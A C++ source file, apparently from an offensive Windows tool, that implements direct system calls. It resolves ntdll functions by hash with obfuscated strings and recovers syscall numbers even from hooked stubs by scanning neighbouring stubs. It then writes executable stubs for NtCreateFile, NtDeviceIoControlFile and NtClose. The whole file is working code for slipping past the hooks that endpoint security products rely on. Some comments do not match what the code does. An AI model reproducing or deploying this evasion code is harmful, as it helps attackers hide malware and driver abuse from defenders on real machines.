#include "Syscalls.h"
#include "Obfuscate.h"
#include <cstring>

#include <initializer_list>
// Intel x64 syscall stub:
//   mov r10, rcx ; mov eax, ssn ; syscall ; ret
// We allocate one RX buffer per imported syscall, patch in the SSN,
// and call into it via a typed function pointer.

namespace sc {

namespace {

uint8_t g_stubCreateFile[16]{};
uint8_t g_stubDevIoCtl[16]{};
uint8_t g_stubClose[16]{};

unsigned long long fnv1a(const char* s) {
    unsigned long long h = 0xcbf29ce484222325ULL;
    while (*s) { h ^= (unsigned char)*s++; h *= 0x100000001b3ULL; }
    return h;
}

// Walk ntdll exports, find the Nt* by hash, return its address.
void* FindExport(unsigned long long target) {
    HMODULE ntdll = GetModuleHandleW(OBFW(L"ntdll.dll"));
    if (!ntdll) return nullptr;
    auto base = (uint8_t*)ntdll;
    auto dos  = (IMAGE_DOS_HEADER*)base;
    auto nt   = (IMAGE_NT_HEADERS*)(base + dos->e_lfanew);
    auto exp  = (IMAGE_EXPORT_DIRECTORY*)(base + nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress);
    auto names    = (DWORD*)(base + exp->AddressOfNames);
    auto ordinals = (WORD*) (base + exp->AddressOfNameOrdinals);
    auto funcs    = (DWORD*)(base + exp->AddressOfFunctions);
    for (DWORD i = 0; i < exp->NumberOfNames; ++i) {
        const char* n = (const char*)(base + names[i]);
        if (fnv1a(n) == target) return base + funcs[ordinals[i]];
    }
    return nullptr;
}

// Pull SSN from the Nt* prologue. On unhooked ntdll the bytes are:
//   4c 8b d1            mov r10, rcx
//   b8 ?? ?? ?? ??      mov eax, SSN
//   f6 04 25 08 03 fe 7f 01    test ...    (ignored)
//   75 03               jne ...
//   0f 05               syscall
// We scan a few patterns to handle hooked stubs (jmp / mov rax, ...).
uint32_t ExtractSsn(void* fn) {
    uint8_t* p = (uint8_t*)fn;

    // Direct unhooked: 4c 8b d1 b8 SSN ...
    if (p[0] == 0x4C && p[1] == 0x8B && p[2] == 0xD1 && p[3] == 0xB8)
        return *(uint32_t*)(p + 4);

    // Hooked: 'jmp' or 'mov rax,addr'. Walk siblings +/- 32 bytes -- adjacent
    // Nt* stubs share SSNs offset by 1, so we can recover by walking neighbors.
    for (int delta = 1; delta < 256; ++delta) {
        for (int dir : { +1, -1 }) {
            uint8_t* q = p + dir * delta * 0x20;
            if (q[0] == 0x4C && q[1] == 0x8B && q[2] == 0xD1 && q[3] == 0xB8) {
                uint32_t neighbor = *(uint32_t*)(q + 4);
                return neighbor + (dir > 0 ? -delta : +delta);
            }
        }
    }
    return 0xFFFFFFFF;
}

bool BuildStub(uint8_t* stub, const char* nameLiteral) {
    void* fn = FindExport(fnv1a(nameLiteral));
    if (!fn) return false;
    uint32_t ssn = ExtractSsn(fn);
    if (ssn == 0xFFFFFFFF) return false;

    DWORD old;
    VirtualProtect(stub, 16, PAGE_EXECUTE_READWRITE, &old);
    // 4c 8b d1            mov r10, rcx
    stub[0] = 0x4C; stub[1] = 0x8B; stub[2] = 0xD1;
    // b8 SSN              mov eax, ssn
    stub[3] = 0xB8;
    *(uint32_t*)(stub + 4) = ssn;
    // 0f 05               syscall
    stub[8] = 0x0F; stub[9] = 0x05;
    // c3                  ret
    stub[10] = 0xC3;
    DWORD discard;
    VirtualProtect(stub, 16, old, &discard);
    return true;
}

} // namespace

bool Init() {
    bool ok = true;
    ok &= BuildStub(g_stubCreateFile, OBF("NtCreateFile"));
    ok &= BuildStub(g_stubDevIoCtl,   OBF("NtDeviceIoControlFile"));
    ok &= BuildStub(g_stubClose,      OBF("NtClose"));
    return ok;
}

NTSTATUS NtCreateFile_Direct(
    PHANDLE FileHandle, ACCESS_MASK DesiredAccess,
    POBJECT_ATTRIBUTES ObjectAttributes, PIO_STATUS_BLOCK IoStatusBlock,
    PLARGE_INTEGER AllocationSize, ULONG FileAttributes, ULONG ShareAccess,
    ULONG CreateDisposition, ULONG CreateOptions,
    PVOID EaBuffer, ULONG EaLength)
{
    using Fn = NTSTATUS (NTAPI*)(PHANDLE, ACCESS_MASK, POBJECT_ATTRIBUTES, PIO_STATUS_BLOCK,
                                 PLARGE_INTEGER, ULONG, ULONG, ULONG, ULONG, PVOID, ULONG);
    return ((Fn)(void*)g_stubCreateFile)(FileHandle, DesiredAccess, ObjectAttributes, IoStatusBlock,
                                  AllocationSize, FileAttributes, ShareAccess,
                                  CreateDisposition, CreateOptions, EaBuffer, EaLength);
}

NTSTATUS NtDeviceIoControlFile_Direct(
    HANDLE FileHandle, HANDLE Event, PIO_APC_ROUTINE ApcRoutine, PVOID ApcContext,
    PIO_STATUS_BLOCK IoStatusBlock, ULONG IoControlCode,
    PVOID InputBuffer, ULONG InputBufferLength,
    PVOID OutputBuffer, ULONG OutputBufferLength)
{
    using Fn = NTSTATUS (NTAPI*)(HANDLE, HANDLE, PIO_APC_ROUTINE, PVOID,
                                 PIO_STATUS_BLOCK, ULONG, PVOID, ULONG, PVOID, ULONG);
    return ((Fn)(void*)g_stubDevIoCtl)(FileHandle, Event, ApcRoutine, ApcContext,
                                IoStatusBlock, IoControlCode,
                                InputBuffer, InputBufferLength,
                                OutputBuffer, OutputBufferLength);
}

NTSTATUS NtClose_Direct(HANDLE Handle) {
    using Fn = NTSTATUS (NTAPI*)(HANDLE);
    return ((Fn)(void*)g_stubClose)(Handle);
}

} // namespace sc
